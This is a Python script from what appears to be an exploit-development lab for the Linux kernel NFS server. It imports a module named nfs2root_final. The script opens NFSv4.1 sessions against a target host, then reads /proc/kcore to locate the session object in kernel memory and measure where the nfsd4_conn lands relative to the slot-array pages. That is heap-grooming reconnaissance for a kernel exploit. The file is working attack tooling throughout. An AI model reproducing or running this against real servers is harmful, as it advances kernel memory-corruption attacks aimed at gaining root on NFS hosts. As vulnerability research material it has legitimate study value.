#!/usr/bin/env python3
"""probe_adj.py -- measure where the session's conn lands relative to its
slot pages (lab oracle: /proc/kcore).

Creates one AUTH_NULL client, one session with N slots (default 42 = one
kmalloc-96 page), finds the session object by its 16-byte sessionid, reads
se_slots[] and se_conns, and prints the physical page relationship between
the slot array and the nfsd4_conn.  Also dumps the page that follows the
last slot page so we can see which cache took it.

usage: sudo python3 probe_adj.py [host] [port] [slots]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402

WIN = int(os.environ.get("NG_WIN", "0x20000000"), 0)
SE_SESSIONID, SE_CONNS, SE_SLOTS = 56, 152, 176


def scan(kc, needle, window=WIN):
    # direct map only: skip the 32 TiB vmemmap segment as well as text/modules
    segs = [s for s in kc.segs
            if s[0] < 0xffffc00000000000 and s[1] - s[0] <= (8 << 30)]
    lo, hi, off = max(segs, key=lambda s: s[1] - s[0])
    end = min(hi, lo + window)
    chunk = 1 << 25
    addr = lo
    while addr < end:
        n = min(chunk, end - addr)
        kc.f.seek(off + (addr - lo))
        try:
            data = kc.f.read(n)
        except OSError:
            addr += n
            continue
        pos = 0
        while True:
            i = data.find(needle, pos)
            if i < 0:
                break
            yield addr + i
            pos = i + 1
        addr += n


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nslots = int(sys.argv[3]) if len(sys.argv) > 3 else 42
    nf = F.NFS(host, port)
    owner = b"adj-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    # carrier session keeps the connection's own conn, so the measured conn
    # is the one allocated by the target session below
    nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 1)]))
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, nslots)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    print("[*] session %s slots=%d" % (sid.hex(), nslots))

    kc = KCore()
    hits = []
    sess = None
    for va in scan(kc, sid):
        hits.append(va)
        cand = va - SE_SESSIONID
        if sess is not None or cand < 0xffff800000000000:
            continue
        try:
            slots0 = struct.unpack("<Q", kc.read(cand + SE_SLOTS, 8))[0]
            head = struct.unpack("<QQ", kc.read(cand + SE_CONNS, 16))
        except ValueError:
            continue
        print("    hit %#x cand %#x (cand%%512=%#x) slots0=%#x conns=%#x/%#x"
              % (va, cand, cand % 512, slots0, head[0], head[1]))
        if not (0xffff800000000000 <= slots0 < 0xffffc90000000000):
            continue
        if not (head[0] == cand + SE_CONNS or
                0xffff800000000000 <= head[0] < 0xffffc90000000000):
            continue
        sess = cand
        print("[*] candidate session object %#x (hit %#x, slots[0]=%#x)"
              % (sess, va, slots0))
    if sess is None:
        print("[!] no valid session object; hits=%s"
              % ", ".join("%#x" % h for h in hits[:6]))
        return 3
    print("[*] %d sessionid hits total" % len(hits))
    raw = kc.read(sess + SE_CONNS, 16)
    conns_next, conns_prev = struct.unpack("<QQ", raw)
    print("[*] session object %#x se_conns.next=%#x prev=%#x"
          % (sess, conns_next, conns_prev))
    slots = []
    for i in range(nslots):
        p = struct.unpack("<Q", kc.read(sess + SE_SLOTS + 8 * i, 8))[0]
        slots.append(p)
    pages = sorted(set(p & ~0xfff for p in slots))
    print("[*] slots[0]=%#x slots[%d]=%#x pages=%s"
          % (slots[0], nslots - 1, slots[-1], ", ".join("%#x" % p for p in pages)))
    maxpage = max(pages)
    for p in pages:
        inside = sum(1 for s in slots if (s & ~0xfff) == p)
        print("    page %#x: %d slots (offsets %#x..%#x)"
              % (p, inside, min(s & 0xfff for s in slots if (s & ~0xfff) == p),
                 max(s & 0xfff for s in slots if (s & ~0xfff) == p)))

    conn = conns_next
    if conn in (0, sess + SE_CONNS):
        print("[!] no conn on se_conns"); return 3
    craw = kc.read(conn, 0x40)
    xp = struct.unpack_from("<Q", craw, 0x10)[0]
    cb = struct.unpack_from("<Q", craw, 0x28)[0]
    ses = struct.unpack_from("<Q", craw, 0x30)[0]
    flags = craw[0x38]
    print("[*] conn %#x (page %#x) cn_xprt=%#x cn_session=%#x cb=%#x flags=%d"
          % (conn, conn & ~0xfff, xp, ses, cb, flags))
    delta = (conn >> 12) - (maxpage >> 12)
    print("[*] conn page is %+d page(s) from the last slot page" % delta)

    nxt = maxpage + 0x1000
    raw = kc.read(nxt, 0x1000)
    nz = sum(1 for b in raw if b)
    conns = sum(1 for o in range(0, 0x1000, 0x40)
                if struct.unpack_from("<Q", raw, o + 0x10)[0] & 0xffff000000000000
                == 0xffff000000000000)
    print("[*] next page %#x: %d/%d nonzero bytes, %d conn-like slots"
          % (nxt, nz, 0x1000, conns))
    for o in range(0, 0x100, 0x10):
        print("    +%03x %s" % (o, raw[o:o + 16].hex(" ")))
    return 0


if __name__ == "__main__":
    sys.exit(main())
